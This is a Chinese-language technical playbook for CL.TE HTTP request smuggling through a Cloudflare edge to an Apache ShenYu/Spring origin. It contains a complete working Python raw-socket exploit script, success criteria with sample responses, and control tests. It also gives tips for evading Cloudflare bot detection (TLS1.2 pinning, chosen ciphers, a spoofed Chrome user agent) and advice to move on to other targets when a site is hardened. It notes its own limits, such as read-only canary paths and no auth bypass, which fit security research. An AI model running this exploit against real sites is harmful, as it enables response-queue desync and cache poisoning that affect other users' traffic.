# Cloudflare 边缘 → Apache ShenYu(Netty)/Spring 的 CL.TE 请求走私

## 适用条件（前置）
1. 目标在 Cloudflare 之后，源站是 Apache ShenYu（Netty）网关 + Spring 应用（错误体形如
   `{"code":502,"msg":"System error.","msgInfo":{"template":"System error."},"data":null,"ts":...}`，
   404 形如 `{"timestamp":...,"path":...,"status":404,"error":"Not Found","requestId":"..."}`）。
2. 客户端必须能建立 **HTTP/1.1 over TLS1.2** 连接：TLS1.3 或 python requests 默认指纹会被 CF 判
   SSL EOF；不带浏览器 UA 会得到 CF 456。受限 cipher 列表（下面脚本）实测可用。
3. 一条 keep-alive 连接即可，无需账号 / Cookie / Token，全程只读。
4. 只往随机 canary 路径打内嵌请求；**不要**打写接口、不要打他人连接（响应队列投毒会影响真实用户）。

## 原理
CF 与源站对同一报文理解不一致：
- CF 见到 `Content-Length` 与 `Transfer-Encoding: chunked` 并存不拒绝，按 Content-Length 收完整报文，
  并把 TE 头原样透传给源站；
- 源站按 chunked 解析，遇到 `0\r\n\r\n` 即认为首个请求体结束，剩余字节被当作**同一 keep-alive
  源站连接上的下一个请求**执行。

所以只要 CL ≥ `5 + len(SMUG)`（`0\r\n\r\n` 占 5 字节），SMUG 就会被源站执行，其响应被 CF 回灌到
客户端同一条连接上。

## 复现（原始 socket，一条命令看两个响应）

```python
# smuggle_probe.py  —  python3 smuggle_probe.py www.example-target.com
import socket, ssl, sys
HOST = sys.argv[1]; PORT = 443
MARK = "1077e3f5c6dc"          # 每次换随机 marker，便于定位回显
SMUG = (f"GET /v1/{MARK}-canary HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"X-Probe: {MARK}\r\n\r\n").encode()

BODY = b"0\r\n\r\n" + SMUG
OUT = (f"POST /v1/app/public/ip/check HTTP/1.1\r\n"
       f"Host: {HOST}\r\n"
       "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n"
       "Content-Type: application/json\r\n"
       f"Content-Length: {5 + len(SMUG)}\r\n"
       "Transfer-Encoding: chunked\r\n"
       "Connection: keep-alive\r\n\r\n").encode() + BODY

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
ctx.maximum_version = ssl.TLSVersion.TLSv1_2                 # 关键：锁 TLS1.2
ctx.set_ciphers("ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
                "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384")

with socket.create_connection((HOST, PORT), timeout=20) as s:
    with ctx.wrap_socket(s, server_hostname=HOST) as ss:
        ss.sendall(OUT); ss.settimeout(8)
        buf = b""
        while True:                      # 必须读到超时/关闭，两个响应可能分片到达
            try: d = ss.recv(65535)
            except socket.timeout: break
            if not d: break
            buf += d
        print(buf.decode("latin1"))
```

## 判据（三条同时成立才算走私成功）
1. **一次收包内出现两个完整响应**（HTTP 状态行各出现一次）。
2. 第二个响应的 `"path"` **逐字等于**内嵌请求路径 `/v1/<MARK>-canary`，状态 404；
   `Server-Timing` 含 `cfOrigin;dur=...`（证明来自源站而非 CF 自身的 404 页）。
3. 外层响应是先回的那条：`200 OK` + `Content-Length: 128` + `{"code":502,"msg":"System error.",...}`。

实测回显（示例）：
```
HTTP/1.1 200 OK ... Content-Length: 128
{"code":502,"msg":"System error.","msgInfo":{"template":"System error."},"data":null,"ts":...}
HTTP/1.1 404 Not Found ... Server-Timing: cfEdge;dur=232,cfOrigin;dur=6 ... Content-Length: 158
{"timestamp":"...","path":"/v1/1077e3f5c6dc-canary","status":404,"error":"Not Found","message":null,"requestId":"..."}
```

## 必做的三条对照
| 对照 | 做法 | 期望 |
|---|---|---|
| 鉴权是否被绕过 | SMUG 换成 `GET /v1/user/getUserInfo` + 同样的 X-Probe | 第二响应 92B `{"code":401,"msg":"Token expire."}` → **未绕过鉴权、未取到用户数据** |
| 帧一致时无错位 | `Content-Length: 5` + `TE: chunked` + body `0\r\n\r\n`（不加 SMUG），随后同连接发一条普通 `GET /v1/app/public/ip/check` | 第一响应 `{"code":502,...}`，第二响应 200 `{"code":0,"msg":"success","data":1}` |
| 污染确实发生 | `Content-Length: 6` + `TE: chunked` + body `0\r\n\r\nG`（CL 比 chunked 帧多 1 字节），随后同连接发普通 GET | 下一发返回 **HTTP 500** Spring error（path=/v1/app/public/ip/check） |

## 边缘硬化（出现任一即该轴已堵，别硬刚）
| 变体 | CF 回显 |
|---|---|
| 双 Content-Length | 400 Bad Request |
| chunk-size 非十六进制（如 `zz`） | 502 Bad Gateway |
| `TE: chunked` + `identity` | 501 Unsupported transfer encoding |
| `Transfer-Encoding : chunked`（冒号前空格） | 400 invalid header name |
（以上均 `Connection: close`，即 CF 自己在边缘拒绝，未到源站。）

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 握手报 SSL EOF / 空回包 | 用了 TLS1.3 或默认 OpenSSL/requests 指纹；锁 TLS1.2 + 指定 cipher + Chrome UA |
| 回 456 | 缺浏览器 UA（CF Bot Management） |
| 只收到外层 200，没有第二响应 | CL 小于 `5+len(SMUG)`（源站拿不到尾字节），或 SMUG 未以 `\r\n\r\n` 正确收尾 |
| 只看到 400/501 | 边缘硬化（见上表），换目标不必再试 |
| 第二个响应是 CF 的 404 HTML | 内嵌请求没到源站；检查 `Server-Timing` 是否含 `cfOrigin` |

## 影响与边界
- 已证实：内嵌请求在源站被执行、响应回灌到客户端连接。
- 现实风险：源站连接池上的**响应队列错位 / 缓存投毒**（上一个请求的响应被投给下一个用户）。
  本条**未验证、未放大、未影响他人连接**；业务鉴权未绕过，未取得任何用户数据。
- 复用时务必定级清楚：能证明的是帧解析不一致 + 内嵌执行，不是越权数据获取。